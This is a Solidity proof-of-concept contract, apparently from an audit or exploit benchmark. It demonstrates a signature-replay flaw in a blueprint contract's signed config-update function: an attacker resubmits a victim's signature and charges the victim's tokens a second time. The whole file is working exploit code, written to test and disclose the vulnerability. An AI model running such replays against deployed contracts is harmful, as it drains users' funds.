// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_456_L04_r1 is ExhibitHarness {
    address victim;
    address attacker = address(0xBAD);

    function _setup() internal {
        victim = vm.addr(0xA11CE);
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);
    }

    function _createAgent() internal returns (bytes32 reqID) {
        vm.prank(victim);
        reqID = blueprint.createAgentWithToken(
            projectId, "proposal", dummyAddress, "https://server", address(mockToken)
        );
        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(projectId, reqID);
    }

    function _updateSig() internal view returns (bytes memory sig) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, "cfg", "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        sig = abi.encodePacked(r, s, v);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _setup();
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        bytes32 reqID = _createAgent();
        bytes memory sig = _updateSig();

        uint256 before = mockToken.balanceOf(victim);

        // legitimate update by victim
        vm.prank(victim);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projectId, reqID, "cfg", sig
        );
        uint256 afterFirst = mockToken.balanceOf(victim);
        assertEq(before - afterFirst, 100e18, "first fee");

        // attacker replays the same signature
        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projectId, reqID, "cfg", sig
        );
        uint256 afterReplay = mockToken.balanceOf(victim);
        assertEq(afterFirst - afterReplay, 100e18, "replay did not drain victim");
        assertTrue(afterReplay < afterFirst, "no fund loss from replay");
    }
}
